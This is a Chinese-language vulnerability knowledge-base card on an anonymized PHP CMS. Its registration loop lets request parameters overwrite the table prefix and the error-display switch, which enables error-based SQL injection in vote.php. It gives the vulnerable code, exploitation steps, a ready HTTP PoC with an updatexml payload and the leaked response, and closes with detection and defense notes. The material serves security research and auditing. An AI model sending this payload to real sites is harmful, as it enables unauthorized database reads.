---
id: web-generic-sqli-global-variable-registration-tblprefix-phpviewerror-error-injection
title: PHP 全局变量注册遍历 $_POST/$_GET（$$k = maddslashes($v)）覆盖表前缀 $tblprefix 与报错开关 $phpviewerror：vote.php 的 FROM {$tblprefix}votes 表名位置报错注入（updatexml 回显）
type: scenario
domain: web
path: web/generic/sqli
technique: global-variable-registration-tblprefix-phpviewerror-sqli
tags:
- php
- sqli
- variable-overwrite
- global-variable-registration
- error-based
- updatexml
- tblprefix
- cms
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1468
  verified_at: '2026-12-21T10:20:12+08:00'
  notes: 已对照原文与全部图片核对：general.inc.php 变量注册循环、base.inc.php 配置变量、vote.php 表前缀拼接、phpviewerror 报错开关与 updatexml 报错回显 payload/响应均一致，CMS 名已匿名；dedup 复核 top related 为同族变量覆盖 SQLi 但注入位置与载荷形态不同，非同链。
url: /docs/web/generic/sqli/web-generic-sqli-global-variable-registration-tblprefix-phpviewerror-error-injection/
draft: false
kb_aliases:
- 全局变量注册 SQL注入
- $$k 变量覆盖
- tblprefix 注入
- 表前缀 注入
- phpviewerror 覆盖
- 变量覆盖 报错注入
---

## 一句话结论

CMS 入口 general.inc.php 在 `include base.inc.php` 之后执行 `foreach(array('_POST','_GET') as $request) foreach($$request as $k => $v) { $k{0} != '_' && $$k = maddslashes($v); }`——任意 GET/POST 键（非 `_` 开头）都会被注册成同名全局变量（值只过一遍 addslashes）。请求 `tblprefix=(select+1)+as+a+where+1=1+and+updatexml(1,make_set(1,2,0x7e,user(),1),1)%23` 覆盖配置变量 `$tblprefix`，表前缀被直接拼进 `vote.php` 的 `SELECT * FROM {$tblprefix}votes WHERE ...`（表名位置）；再覆盖 `$phpviewerror=1|2` 让 `error_reporting(2047)` 生效，MySQL 的 `XPATH syntax error` 把 updatexml 结果回显出来（原文成功报错注入）。

## 原理

- 变量注册循环（general.inc.php，原文 img07 红线「变量覆盖」）：

```php
include_once M_ROOT.'./base.inc.php';
...
foreach(array('_POST','_GET') as $request) {
    foreach($$request as $k => $v) {
        $k{0} != '_' && $$k = maddslashes($v);   // 变量覆盖
    }
}
```

- base.inc.php 是数据库配置文件，定义了 `$tblprefix = 'cms_'`（表前缀）、`$phpviewerror = 0`（0-不报告，1-只报告给管理员，2-报告给所有用户）等全局配置变量。base.inc.php 先 include、注册循环在后，同名请求参数就直接覆盖这些全局变量；键只排除 `_` 开头，值仅过 maddslashes（addslashes 递归）→ payload 不能带引号，用 0x7e 十六进制、子查询、`#` 注释即可。
- 表前缀被拼进 SQL（vote.php，原文 img09）：

```php
if(empty($vid) || !($vote = $db->fetch_one("SELECT * FROM {$tblprefix}votes WHERE vid='$vid' AND checked=1 AND (enddate=0 OR enddate>$timestamp)"))) message('choosevoteitem');
```

  `$tblprefix` 处可注入派生表与条件：`tblprefix=(select 1) as a where 1=1 and updatexml(1,make_set(1,2,0x7e,user(),1),1)#`。
- 报错回显：入口的报错开关仅在 `$phpviewerror == 2 || ($phpviewerror == 1 && $curuser->isadmin())` 时 `error_reporting(2047)`（原文 img11 注释「可被覆盖」）；请求里带 `phpviewerror=1`（普通用户也可）或 `2` 打开报错，SQL 查询错误页（"MySQL Query Error / SQL: ... / Error: XPATH syntax error: ... / Errno.: 1105"）直接回显 updatexml 读到的数据。
- 全站 `$tblprefix` 使用点极多（原文 IDE 搜索：256 个文件 8079 处结果），作者只选了 vote.php 作为注入点。

## 触发条件

- 存在 `$$k = ...` 风格的全量变量注册（或 extract / register_globals），且配置文件先被 include、请求变量后注册。
- 有配置变量（表前缀 $tblprefix）被拼进 SQL 的表名/关键字位置（不能预处理）。
- 有可覆盖的报错开关（$phpviewerror）或站点本身 display_errors 开启；MySQL 支持 updatexml（5.1–5.7，8.0 已移除）。
- 请求值经过 addslashes：payload 需避开引号（十六进制 0x7e、子查询、# 注释）。

## 利用步骤

1. 审计/黑盒发现入口的变量注册循环：请求任意非 `_` 开头的参数名（如 `?tblprefix=xxx`）观察是否影响页面/触发 SQL 错误。
2. 定位使用 $tblprefix 的 SQL 位置（vote.php：`SELECT * FROM {$tblprefix}votes ...`）。
3. 覆盖报错开关：`phpviewerror=1`（或 2），让 error_reporting(2047) 生效，页面出现 MySQL Query Error。
4. 发送表前缀注入 payload（URL 中 `+` 为空格）：
   `GET /vote.php?vid=1&phpviewerror=1&tblprefix=(select+1)+as+a+where+1=1+and+updatexml(1,make_set(1,2,0x7e,user(),1),1)%23`
5. 从报错中读回显（updatexml 约 32 字节截断，分段读）。

## PoC

```http
GET /vote.php?vid=1&phpviewerror=1&tblprefix=(select+1)+as+a+where+1=1+and+updatexml(1,make_set(1,2,0x7e,user(),1),1)%23 HTTP/1.1
Host: target
```

响应（原文 img12 节选，CMS 名已匿名）：

```html
<b>某 CMS Info:</b> MySQL Query Error<br />
<b>Time:</b> 2018-3-23 18:50<br />
<b>SQL:</b> SELECT * FROM [tblprefix]mession WHERE msid='gWhUqI' AND onlineip='127.0.0.1'<br />
<b>Error:</b> XPATH syntax error: '',root@localhost'<br />
<b>Errno.:</b> 1105
```

## 变体与关联

- 关联 [[web-generic-sqli-variable-overwrite-str-replace-table-addslashes-nul-bypass]]：同为变量变量注册（$$key = $value）+ addslashes 的 PHP SQL 注入，但那张是覆盖违禁词替换表 $limit_words、用 `%00` 拼出 `\0\` 还原裸引号；本卡是直接覆盖表前缀变量注进表名位置 + 覆盖报错开关开 error_reporting（无引号 payload）。
- 关联 [[web-generic-sqli-dedecms56-buy-action-parse-str-cfg-dbprefix-sqli]]：同为覆盖表前缀变量做注入，那张走 parse_str 加密 oracle 还原 cfg_dbprefix；本卡为 GET/POST 直接注册。
- 关联 [[web-generic-sqli-thinkcmf16-login-extract-post-where-exp-stacked-update]]：extract($_POST) 任意变量注册的另一形态。
- 变体：可覆盖的配置变量不止表前缀——报错开关 $phpviewerror（0/1/2）、$dbhost 等也可覆盖（原文提到可把数据库连接指向外连库，通过安装步 step=5 的 mysql_connect 校验）。
- 边界：值过 addslashes 需用无引号 payload；`$k{0}` 写法仅 PHP 5 有效；MySQL 8.0 无 updatexml 时换其他报错函数或盲注。

## 检测与防御

- 检测：请求参数名命中配置变量名（tblprefix/phpviewerror/dbhost…）；SQL 报错页出现 `XPATH syntax error`；`FROM (select 1) as a` 之类异常表名。
- 防御：不用 `$$k`/extract 变量注册，显式 `$_GET`/`$_POST` 取值；表前缀等配置变量不与请求变量同名；表名白名单/固定前缀；display_errors=Off，error_reporting 不随请求变量变化。
